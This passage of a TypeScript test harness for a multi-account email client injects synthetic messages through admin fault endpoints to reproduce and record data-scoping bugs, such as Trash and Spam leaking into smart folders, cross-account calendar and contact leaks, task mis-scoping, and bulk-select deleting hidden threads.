        sqliteMessageCountAfterSync: res.sqliteMessageCountAfterSync,
        attachmentCountAfterSync: res.attachmentCountAfterSync,
      });

      return `ok=${res.ok} oldId=${res.oldMessageId} newId=${res.newMessageIdAfterMove} attMsgId=${res.attachmentMessageIdAfterMove} fkErrs=${res.fkConsoleErrors.length} actionFailErrs=${res.actionFailedConsoleErrors.length} starErrs=${res.starAfterMoveConsoleErrors.length} postSyncMsgs=${res.sqliteMessageCountAfterSync} postSyncAtts=${res.attachmentCountAfterSync}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 73: Live UI Smart Folders ("Unread" & "Has Attachments") Trash/Spam Leak.
 *
 * Targets:
 * - `src/services/search/searchQueryBuilder.ts:71-189` (`buildSearchQuery`)
 * - `src/services/search/smartFolderQuery.ts:47-137` (`getSmartFolderSearchQuery`, `getSmartFolderUnreadCount`, `mapSmartFolderRows`)
 *
 * `buildSearchQuery()` queries `FROM messages m` with NO exclusion of `TRASH`, `SPAM`, or `SNOOZED`
 * labels (unless the user explicitly passes `label:trash` / `label:spam`). `mapSmartFolderRows()`
 * only filters `is_filtered === 0`, and `getSmartFolderUnreadCount()` counts all matching unread
 * messages including Trash and Spam. Consequently, trashed and spam unread/attachment emails leak
 * directly into the built-in "Unread" (`is:unread`) and "Has Attachments" (`has:attachment`) Smart
 * Folders AND inflate their Sidebar unread count badges.
 */
async function runWave73UiSmartFolderTrashSpamLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = `${Date.now().toString(36)}`;
  const now = Date.now();

  // Test across Gmail and IMAP to prove the leak is provider-agnostic
  const targetMailboxes = (["gmail", "imap"] as const)
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const plans: Array<{
    mb: MailboxSpec;
    legitSubject: string;
    trashedSubject: string;
    spamSubject: string;
  }> = [];

  for (const mb of targetMailboxes) {
    const legitSubject = `W73 Legit Control ${mb.accountId} ${tag}`;
    const trashedSubject = `W73 Trashed Secret ${mb.accountId} ${tag}`;
    const spamSubject = `W73 Spam Phish ${mb.accountId} ${tag}`;
    plans.push({ mb, legitSubject, trashedSubject, spamSubject });

    await safeAttack("wave73-inject", mb.accountId, `${mb.providerKind}-inject-smart-folder-msgs`, async () => {
      const legitRaw = buildMimeMessage({
        from: `W73 Colleague <colleague-${mb.accountId}@wave73.test>`,
        to: [mb.email],
        subject: legitSubject,
        date: new Date(now - 30_000),
        messageId: `<wave73-legit-${mb.accountId}-${tag}@wave73.test>`,
        textBody: `Legitimate unread control email with attachment for ${mb.accountId}.`,
        attachments: [
          {
            filename: `w73-legit-${mb.accountId}-${tag}.txt`,
            contentType: "text/plain",
            content: `Legit attachment content ${tag}`,
          },
        ],
      });
      const trashedRaw = buildMimeMessage({
        from: `W73 HR <hr-${mb.accountId}@wave73.test>`,
        to: [mb.email],
        subject: trashedSubject,
        date: new Date(now - 20_000),
        messageId: `<wave73-trash-${mb.accountId}-${tag}@wave73.test>`,
        textBody: `Confidential unread email that user will trash for ${mb.accountId}.`,
        attachments: [
          {
            filename: `w73-trashed-${mb.accountId}-${tag}.txt`,
            contentType: "text/plain",
            content: `Confidential trashed attachment ${tag}`,
          },
        ],
      });
      const spamRaw = buildMimeMessage({
        from: `W73 Phisher <phish-${mb.accountId}@wave73.test>`,
        to: [mb.email],
        subject: spamSubject,
        date: new Date(now - 10_000),
        messageId: `<wave73-spam-${mb.accountId}-${tag}@wave73.test>`,
        textBody: `Phishing unread email that user will mark as spam for ${mb.accountId}.`,
        attachments: [
          {
            filename: `w73-spam-${mb.accountId}-${tag}.txt`,
            contentType: "text/plain",
            content: `Spam attachment payload ${tag}`,
          },
        ],
      });

      for (const raw of [legitRaw, trashedRaw, spamRaw]) {
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: raw.toString("base64"),
        });
      }
      return `injected 3 unread attachment msgs (tag=${tag})`;
    });
  }

  // Trigger sync so all messages + attachment rows land in SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 5000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));

  for (const plan of plans) {
    await safeAttack("wave73-smart-folder-leak", plan.mb.accountId, `${plan.mb.providerKind}-smart-folder-check`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        legitVisibleInUnreadSf: boolean;
        trashedVisibleInUnreadSf: boolean;
        spamVisibleInUnreadSf: boolean;
        legitVisibleInAttachmentsSf: boolean;
        trashedVisibleInAttachmentsSf: boolean;
        spamVisibleInAttachmentsSf: boolean;
        hasAttachmentsBadgeBefore: number | null;
        hasAttachmentsBadgeAfter: number | null;
        sqliteTrashedLabels: string[];
        sqliteSpamLabels: string[];
        sqliteTrashedIsRead: number | null;
        sqliteSpamIsRead: number | null;
        error?: string;
      }>(ep.adminUrl, "/fault/ui-smart-folder-trash-spam-leak", {
        targetAccountId: plan.mb.accountId,
        targetEmail: plan.mb.email,
        legitSubject: plan.legitSubject,
        trashedSubject: plan.trashedSubject,
        spamSubject: plan.spamSubject,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-smart-folder-trash-spam-leak", {
        targetAccountId: plan.mb.accountId,
        targetProviderKind: plan.mb.providerKind,
        targetEmail: plan.mb.email,
        legitSubject: plan.legitSubject,
        trashedSubject: plan.trashedSubject,
        spamSubject: plan.spamSubject,
        uiOk: res.ok,
        uiError: res.error,
        legitVisibleInUnreadSf: res.legitVisibleInUnreadSf,
        trashedVisibleInUnreadSf: res.trashedVisibleInUnreadSf,
        spamVisibleInUnreadSf: res.spamVisibleInUnreadSf,
        legitVisibleInAttachmentsSf: res.legitVisibleInAttachmentsSf,
        trashedVisibleInAttachmentsSf: res.trashedVisibleInAttachmentsSf,
        spamVisibleInAttachmentsSf: res.spamVisibleInAttachmentsSf,
        hasAttachmentsBadgeBefore: res.hasAttachmentsBadgeBefore,
        hasAttachmentsBadgeAfter: res.hasAttachmentsBadgeAfter,
        sqliteTrashedLabels: res.sqliteTrashedLabels,
        sqliteSpamLabels: res.sqliteSpamLabels,
        sqliteTrashedIsRead: res.sqliteTrashedIsRead,
        sqliteSpamIsRead: res.sqliteSpamIsRead,
      });

      return `ok=${res.ok} unreadSf(legit=${res.legitVisibleInUnreadSf},trash=${res.trashedVisibleInUnreadSf},spam=${res.spamVisibleInUnreadSf}) attSf(legit=${res.legitVisibleInAttachmentsSf},trash=${res.trashedVisibleInAttachmentsSf},spam=${res.spamVisibleInAttachmentsSf}) badge=${res.hasAttachmentsBadgeBefore}->${res.hasAttachmentsBadgeAfter}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 74: Live UI Unified Mailbox Composer Cross-Account Calendar Availability Leak.
 *
 * Targets:
 *   - `src/components/composer/ShareAvailabilityModal.tsx:24`
 *     (`const activeAccountId = useAccountStore((s) => s.activeAccountId)`)
 *   - `src/components/composer/EditorToolbar.tsx:220-224`
 *
 * While `Composer.tsx:90-98` binds the composer to `useComposerStore((s) => s.accountId)`,
 * `ShareAvailabilityModal` ignores `composerStore.accountId` and always queries
 * `getCalendarEventsInRange(useAccountStore.activeAccountId, ...)`.
 *
 * When the active account (Account A / Gmail) has a FREE calendar and a non-active account
 * (Account B: IMAP, Proton, EWS, MS Graph) is 100% BOOKED for the next 14 days, replying to
 * Account B's thread from Unified Mailbox ("All Accounts") and clicking "Slots" ("Share
 * Availability (Calendar Slots)") exposes and inserts Account A's free slots into Account B's
 * outgoing email instead of reporting "No open daytime slots found over the next 5 days."
 */
async function runWave74UiUnifiedComposerAvailabilityLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const seenProviders = new Set<string>();
  const targets = manifest.mailboxes.filter((m) => {
    if (seenProviders.has(m.providerKind)) return false;
    seenProviders.add(m.providerKind);
    return true;
  });

  const activeMb = targets.find((m) => m.providerKind === "gmail") ?? targets[0];
  if (!activeMb) return;
  const nonActiveTargets = targets.filter((m) => m.accountId !== activeMb.accountId);
  const ts = Date.now();

  // Step 1: Ensure active account (Account A / Gmail) has 0 calendar events (100% FREE)
  await safeAttack("wave74-seed-cal", activeMb.accountId, `${activeMb.providerKind}-free`, async () => {
    const res = await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/seed-calendar-availability", {
      accountId: activeMb.accountId,
      busy: false,
    });
    if (!res.ok) throw new Error(`Failed to clear calendar events for ${activeMb.accountId}`);
  });

  const items: Array<{ mb: (typeof nonActiveTargets)[number]; subject: string }> = [];

  // Step 2: Book every non-active account 100% busy for the next 14 days + inject an INBOX email
  for (const mb of nonActiveTargets) {
    const subject = `W74-UNIFIED-AVAIL-${mb.providerKind.toUpperCase()}-${ts}`;

    await safeAttack("wave74-seed-cal", mb.accountId, `${mb.providerKind}-busy`, async () => {
      const res = await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/seed-calendar-availability", {
        accountId: mb.accountId,
        busy: true,
        eventId: `w74-busy-${mb.accountId}-${ts}`,
        summary: `W74 ALL-WEEK BUSY BLOCK (${mb.providerKind.toUpperCase()})`,
      });
      if (!res.ok) throw new Error(`Failed to seed busy block for ${mb.accountId}`);
    });

    const raw = buildMimeMessage({
      from: `Scheduling Partner <w74-sender-${mb.providerKind}@chaos.test>`,
      to: [mb.email],
      subject,
      date: new Date(ts - 10_000),
      messageId: `<w74-orig-${mb.providerKind}-${ts}@chaos.test>`,
      textBody: `Wave 74 scheduling thread for ${mb.accountId}. Please share your available slots.`,
      htmlBody: `<p>Wave 74 scheduling thread for <strong>${mb.accountId}</strong>. Please share your available slots.</p>`,
    });

    await safeAttack("wave74-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    });

    items.push({ mb, subject });
  }

  // Sync so all injected messages land in SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  // Step 3: For each non-active account, open Reply in Unified Mailbox -> open ShareAvailabilityModal
  for (const item of items) {
    await safeAttack("wave74-unified-avail", item.mb.accountId, `${item.mb.providerKind}-slots`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        slotCount: number;
        hasEmptyState: boolean;
        canInsert: boolean;
        insertedLeakedAvailability: boolean;
        targetBusyEventCountInDb: number;
        activeBusyEventCountInDb: number;
        error?: string;
      }>(ep.adminUrl, "/fault/ui-unified-composer-availability", {
        activeAccountId: activeMb.accountId,
        activeEmail: activeMb.email,
        targetAccountId: item.mb.accountId,
        targetEmail: item.mb.email,
        subject: item.subject,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-unified-composer-availability", {
        activeAccountId: activeMb.accountId,
        activeEmail: activeMb.email,
        targetAccountId: item.mb.accountId,
        targetProviderKind: item.mb.providerKind,
        targetEmail: item.mb.email,
        subject: item.subject,
        uiOk: res.ok,
        uiError: res.error,
        slotCount: res.slotCount,
        hasEmptyState: res.hasEmptyState,
        canInsert: res.canInsert,
        insertedLeakedAvailability: res.insertedLeakedAvailability,
        targetBusyEventCountInDb: res.targetBusyEventCountInDb,
        activeBusyEventCountInDb: res.activeBusyEventCountInDb,
      });

      return `ok=${res.ok} slots=${res.slotCount} emptyState=${res.hasEmptyState} canInsert=${res.canInsert} insertedLeak=${res.insertedLeakedAvailability} dbBusy(target=${res.targetBusyEventCountInDb},active=${res.activeBusyEventCountInDb})${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 75: Live UI `ContactSidebar` Cross-Account & Trash/Spam Data Leak + Unified Mailbox
 * Cross-Account Compose Leak.
 *
 * Targets:
 *   - `src/components/email/ContactSidebar.tsx:98-113`
 *     (`getContactStats(email)`, `getRecentThreadsWithContact(email)`,
 *      `getAttachmentsFromContact(email)`, `getLatestAuthResult(email)` — none scoped to `accountId`)
 *   - `src/services/db/contacts.ts:188-219, 249-263, 300-311`
 *     (SQL queries lack `account_id = $accountId` and lack `TRASH`/`SPAM` `thread_labels` exclusions)
 *   - `src/components/email/ContactSidebar.tsx:120-122`
 *     (`openComposer({ mode: "new", to: [email] })` omits `accountId`, leaking wrong-account identity
 *      when clicking "Send email" on a non-active account's thread in Unified Mailbox)
 */
async function runWave75UiContactSidebarLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const activeMb = manifest.mailboxes.find((m) => m.providerKind === "gmail") ?? manifest.mailboxes[0];
  const otherMb = manifest.mailboxes.find((m) => m.providerKind === "imap")
    ?? manifest.mailboxes.find((m) => m.accountId !== activeMb?.accountId);
  if (!activeMb || !otherMb) return;

  const ts = Date.now();
  const sharedSenderEmail = `w75-shared-${ts}@chaos.test`;
  const sharedFrom = `Shared Partner <${sharedSenderEmail}>`;

  const legitSubjectA = `W75-LEGIT-A-${ts}`;
  const legitFilenameA = `w75-legit-a-${ts}.txt`;
  const trashedSubjectA = `W75-TRASH-A-${ts}`;
  const trashedFilenameA = `w75-trashed-secret-${ts}.txt`;
  const spamSubjectA = `W75-SPAM-A-${ts}`;
  const spamFilenameA = `w75-spam-bait-${ts}.txt`;
  const privateSubjectB = `W75-PRIVATE-B-${ts}`;
  const privateFilenameB = `w75-private-b-salary-${ts}.txt`;
  const composeSubject = `W75-CONTACT-COMPOSE-${ts}`;
  const composeToken = `W75_CONTACT_COMPOSE_TOKEN_${ts}`;

  await safeAttack("wave75-inject", activeMb.accountId, `${activeMb.providerKind}-inject-contact-msgs`, async () => {
    const msgs = [
      buildMimeMessage({
        from: sharedFrom,
        to: [activeMb.email],
        subject: legitSubjectA,
        date: new Date(ts - 40_000),
        messageId: `<w75-legit-a-${ts}@chaos.test>`,
        textBody: `Wave 75 legitimate Account A email from ${sharedSenderEmail}.`,
        attachments: [
          { filename: legitFilenameA, contentType: "text/plain", content: `Legit file A (${ts})` },
        ],
      }),
      buildMimeMessage({
        from: sharedFrom,
        to: [activeMb.email],
        subject: trashedSubjectA,
        date: new Date(ts - 30_000),
        messageId: `<w75-trash-a-${ts}@chaos.test>`,
        textBody: `Wave 75 trashed Account A email from ${sharedSenderEmail}.`,
        attachments: [
          { filename: trashedFilenameA, contentType: "text/plain", content: `Trashed secret A (${ts})` },
        ],
      }),
      buildMimeMessage({
        from: sharedFrom,
        to: [activeMb.email],
        subject: spamSubjectA,
        date: new Date(ts - 20_000),
        messageId: `<w75-spam-a-${ts}@chaos.test>`,
        textBody: `Wave 75 spam Account A email from ${sharedSenderEmail}.`,
        attachments: [
          { filename: spamFilenameA, contentType: "text/plain", content: `Spam bait A (${ts})` },
        ],
      }),
    ];
    for (const raw of msgs) {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: activeMb.providerKind,
        email: activeMb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    }
    return `injected 3 msgs into ${activeMb.accountId}`;
  });

  await safeAttack("wave75-inject", otherMb.accountId, `${otherMb.providerKind}-inject-private-msg`, async () => {
    const privateRaw = buildMimeMessage({
      from: sharedFrom,
      to: [otherMb.email],
      subject: privateSubjectB,
      date: new Date(ts - 10_000),
      messageId: `<w75-private-b-${ts}@chaos.test>`,
      textBody: `Wave 75 confidential Account B email from ${sharedSenderEmail}.`,
      attachments: [
        { filename: privateFilenameB, contentType: "text/plain", content: `Confidential salary B (${ts})` },
      ],
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: otherMb.providerKind,
      email: otherMb.email,
      mailbox: "INBOX",
      rawBase64: privateRaw.toString("base64"),
    });
    return `injected private msg into ${otherMb.accountId}`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  await safeAttack("wave75-contact-sidebar", activeMb.accountId, "contact-sidebar-leak-check", async () => {
    const res = await adminFaultJson<{
      ok: boolean;
      legitThreadVisible: boolean;
      legitAttachmentVisible: boolean;
      crossAccountThreadLeaked: boolean;
      crossAccountAttachmentLeaked: boolean;
      trashedThreadLeaked: boolean;
      trashedAttachmentLeaked: boolean;
      spamThreadLeaked: boolean;
      spamAttachmentLeaked: boolean;
      reportedEmailCount: number | null;
      sqliteTrashedLabels: string[];
      sqliteSpamLabels: string[];
      error?: string;
    }>(ep.adminUrl, "/fault/ui-contact-sidebar-leak", {
      activeAccountId: activeMb.accountId,
      activeEmail: activeMb.email,
      otherAccountId: otherMb.accountId,
      otherEmail: otherMb.email,
      legitSubjectA,
      legitFilenameA,
      trashedSubjectA,
      trashedFilenameA,
      spamSubjectA,
      spamFilenameA,
      privateSubjectB,
      privateFilenameB,
      composeSubject,
      composeToken,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-contact-sidebar-leak", {
      activeAccountId: activeMb.accountId,
      activeProviderKind: activeMb.providerKind,
      activeEmail: activeMb.email,
      otherAccountId: otherMb.accountId,
      otherProviderKind: otherMb.providerKind,
      otherEmail: otherMb.email,
      sharedSenderEmail,
      legitSubjectA,
      legitFilenameA,
      trashedSubjectA,
      trashedFilenameA,
      spamSubjectA,
      spamFilenameA,
      privateSubjectB,
      privateFilenameB,
      composeToken,
      uiOk: res.ok,
      uiError: res.error,
      legitThreadVisible: res.legitThreadVisible,
      legitAttachmentVisible: res.legitAttachmentVisible,
      crossAccountThreadLeaked: res.crossAccountThreadLeaked,
      crossAccountAttachmentLeaked: res.crossAccountAttachmentLeaked,
      trashedThreadLeaked: res.trashedThreadLeaked,
      trashedAttachmentLeaked: res.trashedAttachmentLeaked,
      spamThreadLeaked: res.spamThreadLeaked,
      spamAttachmentLeaked: res.spamAttachmentLeaked,
      reportedEmailCount: res.reportedEmailCount,
      sqliteTrashedLabels: res.sqliteTrashedLabels,
      sqliteSpamLabels: res.sqliteSpamLabels,
    });

    return `ok=${res.ok} legit(t=${res.legitThreadVisible},a=${res.legitAttachmentVisible}) xAcctLeak(t=${res.crossAccountThreadLeaked},a=${res.crossAccountAttachmentLeaked}) trashLeak(t=${res.trashedThreadLeaked},a=${res.trashedAttachmentLeaked}) spamLeak(t=${res.spamThreadLeaked},a=${res.spamAttachmentLeaked}) count=${res.reportedEmailCount}${res.error ? ` err=${res.error}` : ""}`;
  });

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 76: Multi-Account TasksPage Cross-Account Read Leak, Missing Own Tasks,
 * Cross-Account Write Corruption & Sidebar Badge Drift.
 *
 * Targets src/components/tasks/TasksPage.tsx:34-36 where `accounts.find((a) => a.isActive)`
 * is used instead of `useAccountStore((s) => s.activeAccountId)`. Because `account.isActive`
 * means "enabled" (true for all configured accounts), `TasksPage` always binds to `accounts[0]`
 * regardless of which account the user switches to.
 */
async function runWave76UiTasksAccountScope(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const ts = Date.now();
  const accountA = manifest.mailboxes[0];
  const accountB =
    manifest.mailboxes.find((m) => m.providerKind === "imap") ??
    manifest.mailboxes.find((m) => m.accountId !== accountA?.accountId);
  if (!accountA || !accountB) return;

  const subjectB = `Wave76 Task Anchor B ${ts}`;
  const privateTaskA = `W76 Confidential Account A Task ${ts}`;
  const threadTaskB = `W76 Account B Thread Task ${ts}`;
  const quickAddTaskB = `W76 Account B QuickAdd Task ${ts}`;

  await safeAttack("wave76-inject", accountB.accountId, `${accountB.providerKind}-inject-task-anchor`, async () => {
    const raw = buildMimeMessage({
      from: `Colleague <colleague-${ts}@chaos.test>`,
      to: [accountB.email],
      subject: subjectB,
      date: new Date(ts - 10_000),
      messageId: `<w76-anchor-b-${ts}@chaos.test>`,
      textBody: `Wave 76 task anchor email for ${accountB.accountId}.`,
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: accountB.providerKind,
      email: accountB.email,
      mailbox: "INBOX",
      rawBase64: raw.toString("base64"),
    });
    return `injected anchor msg into ${accountB.accountId}`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));

  await safeAttack("wave76-tasks-account-scope", accountB.accountId, "tasks-page-account-scope-check", async () => {
    const res = await adminFaultJson<{
      ok: boolean;
      privateTaskACreatedOnA: boolean;
      threadTaskBCreatedInSidebar: boolean;
      privateTaskALeakedOnB: boolean;
      threadTaskBVisibleOnB: boolean;
      privateTaskAAccountId: string | null;
      threadTaskBAccountId: string | null;
      quickAddTaskBAccountId: string | null;
      tasksBadgeOnB: number | null;
      expectedIncompleteCountB: number;
      error?: string;
    }>(ep.adminUrl, "/fault/ui-tasks-account-scope", {
      accountAId: accountA.accountId,
      accountAEmail: accountA.email,
      accountBId: accountB.accountId,
      accountBEmail: accountB.email,
      subjectB,
      privateTaskA,
      threadTaskB,
      quickAddTaskB,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-tasks-account-scope", {
      accountAId: accountA.accountId,
      accountAProviderKind: accountA.providerKind,
      accountAEmail: accountA.email,
      accountBId: accountB.accountId,
      accountBProviderKind: accountB.providerKind,
      accountBEmail: accountB.email,
      subjectB,
      privateTaskA,
      threadTaskB,
      quickAddTaskB,
      uiOk: res.ok,
      uiError: res.error,
      privateTaskACreatedOnA: res.privateTaskACreatedOnA,
      threadTaskBCreatedInSidebar: res.threadTaskBCreatedInSidebar,
      privateTaskALeakedOnB: res.privateTaskALeakedOnB,
      threadTaskBVisibleOnB: res.threadTaskBVisibleOnB,
      privateTaskAAccountId: res.privateTaskAAccountId,
      threadTaskBAccountId: res.threadTaskBAccountId,
      quickAddTaskBAccountId: res.quickAddTaskBAccountId,
      tasksBadgeOnB: res.tasksBadgeOnB,
      expectedIncompleteCountB: res.expectedIncompleteCountB,
    });

    return `ok=${res.ok} leakedA=${res.privateTaskALeakedOnB} visibleB=${res.threadTaskBVisibleOnB} quickAddAcct=${res.quickAddTaskBAccountId} expectedAcct=${accountB.accountId} badge=${res.tasksBadgeOnB}/${res.expectedIncompleteCountB}${res.error ? ` err=${res.error}` : ""}`;
  });

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 77: Search-Filtered Bulk Selection ("Select all" & Shift+Click Range) Hidden-Thread Destruction.
 *
 * Targets:
 * - `src/stores/threadStore.ts:86-89` (`selectAll()` selects all `get().threads` instead of
 *   `filteredThreads`/`visibleThreads`, while `EmailList.tsx:1006,1017` advertises
 *   `totalCount={filteredThreads.length}` and wires `onSelectAll={selectAll}`).
 * - `src/stores/threadStore.ts:66-84` (`selectThreadRange()` slices unfiltered `get().threads`
 *   between anchor and target, silently selecting hidden non-matching threads in between).
 */
async function runWave77UiSearchBulkSelectHiddenDataLoss(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const ts = Date.now();
  const accountA = manifest.mailboxes[0];
  const accountB =
    manifest.mailboxes.find((m) => m.providerKind === "imap") ??
    manifest.mailboxes.find((m) => m.accountId !== accountA?.accountId);
  if (!accountA || !accountB) return;

  const selectAllToken = `w77selall${ts}`;
  const promo1Subject = `W77 Promo Alpha ${selectAllToken}`;
  const promo2Subject = `W77 Promo Beta ${selectAllToken}`;
  const innocentASubject = `W77 Important Contract KeepMe ${ts}`;

  const rangeToken = `w77range${ts}`;
  const rangeOldSubject = `W77 Range Old ${rangeToken}`;
  const innocentBMidSubject = `W77 Innocent Middle KeepMe ${ts}`;
  const rangeNewSubject = `W77 Range New ${rangeToken}`;

  await safeAttack("wave77-inject-a", accountA.accountId, `${accountA.providerKind}-inject-selectall-set`, async () => {
    const msgs = [
      {
        subject: promo1Subject,
        date: new Date(ts - 30_000),
        msgId: `<w77-promo1-${ts}@chaos.test>`,
        body: `Promotional message 1 matching ${selectAllToken}.`,
      },
      {
        subject: innocentASubject,
        date: new Date(ts - 20_000),
        msgId: `<w77-innocent-a-${ts}@chaos.test>`,
        body: `Critical signed contract that must NOT be deleted.`,
      },
      {
        subject: promo2Subject,
        date: new Date(ts - 10_000),
        msgId: `<w77-promo2-${ts}@chaos.test>`,
        body: `Promotional message 2 matching ${selectAllToken}.`,
      },
    ];
    for (const m of msgs) {
      const raw = buildMimeMessage({
        from: `Sender A <sender-a-${ts}@chaos.test>`,
        to: [accountA.email],
        subject: m.subject,
        date: m.date,
        messageId: m.msgId,
        textBody: m.body,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: accountA.providerKind,
        email: accountA.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    }
    return `injected 3 messages (2 matching ${selectAllToken}, 1 innocent) into ${accountA.accountId}`;
  });

  await safeAttack("wave77-inject-b", accountB.accountId, `${accountB.providerKind}-inject-range-set`, async () => {
    const msgs = [
      {
        subject: rangeOldSubject,
        date: new Date(ts - 300_000),
        msgId: `<w77-range-old-${ts}@chaos.test>`,
        body: `Older range message matching ${rangeToken}.`,
      },
      {
        subject: innocentBMidSubject,
        date: new Date(ts - 200_000),
        msgId: `<w77-innocent-b-mid-${ts}@chaos.test>`,
        body: `Innocent middle message sitting between range matches — must NOT be deleted.`,
      },
      {
        subject: rangeNewSubject,
        date: new Date(ts - 100_000),
        msgId: `<w77-range-new-${ts}@chaos.test>`,
        body: `Newer range message matching ${rangeToken}.`,
      },
    ];
    for (const m of msgs) {
      const raw = buildMimeMessage({
        from: `Sender B <sender-b-${ts}@chaos.test>`,
        to: [accountB.email],
        subject: m.subject,
        date: m.date,
        messageId: m.msgId,
        textBody: m.body,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: accountB.providerKind,
        email: accountB.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    }
    return `injected 3 ordered messages (rangeOld, innocentMid, rangeNew) into ${accountB.accountId}`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));

  await safeAttack("wave77-search-bulk-select", accountA.accountId, "search-filtered-bulk-select-delete", async () => {
    const res = await adminFaultJson<{
      ok: boolean;
      selectAllVisibleCountBefore: number;
      selectAllReportedCount: number | null;
      promo1TrashedAfter: boolean;
      promo2TrashedAfter: boolean;
      innocentATrashedAfter: boolean;
      innocentAInInboxAfter: boolean;
      rangeVisibleCountBefore: number;
      rangeReportedCount: number | null;
      rangeNewTrashedAfter: boolean;
      rangeOldTrashedAfter: boolean;
      innocentBMidTrashedAfter: boolean;
      innocentBMidInInboxAfter: boolean;
      error?: string;
    }>(ep.adminUrl, "/fault/ui-search-bulk-select", {
      accountAId: accountA.accountId,
      accountAEmail: accountA.email,
      accountBId: accountB.accountId,
      accountBEmail: accountB.email,
      selectAllToken,
      promo1Subject,
      promo2Subject,
      innocentASubject,
      rangeToken,
      rangeNewSubject,
      rangeOldSubject,
      innocentBMidSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-search-bulk-select", {
      accountAId: accountA.accountId,
      accountAProviderKind: accountA.providerKind,
      accountAEmail: accountA.email,
      accountBId: accountB.accountId,
      accountBProviderKind: accountB.providerKind,
      accountBEmail: accountB.email,
      selectAllToken,
      promo1Subject,
      promo2Subject,
      innocentASubject,
      rangeToken,
      rangeNewSubject,
      rangeOldSubject,
      innocentBMidSubject,
      uiOk: res.ok,
      uiError: res.error,
      selectAllVisibleCountBefore: res.selectAllVisibleCountBefore,
      selectAllReportedCount: res.selectAllReportedCount,
      promo1TrashedAfter: res.promo1TrashedAfter,
      promo2TrashedAfter: res.promo2TrashedAfter,
      innocentATrashedAfter: res.innocentATrashedAfter,
      innocentAInInboxAfter: res.innocentAInInboxAfter,
      rangeVisibleCountBefore: res.rangeVisibleCountBefore,
      rangeReportedCount: res.rangeReportedCount,
      rangeNewTrashedAfter: res.rangeNewTrashedAfter,
      rangeOldTrashedAfter: res.rangeOldTrashedAfter,
      innocentBMidTrashedAfter: res.innocentBMidTrashedAfter,
      innocentBMidInInboxAfter: res.innocentBMidInInboxAfter,
    });

    return `ok=${res.ok} selAll=(vis=${res.selectAllVisibleCountBefore},rep=${res.selectAllReportedCount},innATrashed=${res.innocentATrashedAfter}) range=(vis=${res.rangeVisibleCountBefore},rep=${res.rangeReportedCount},innBTrashed=${res.innocentBMidTrashedAfter})${res.error ? ` err=${res.error}` : ""}`;
  });

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
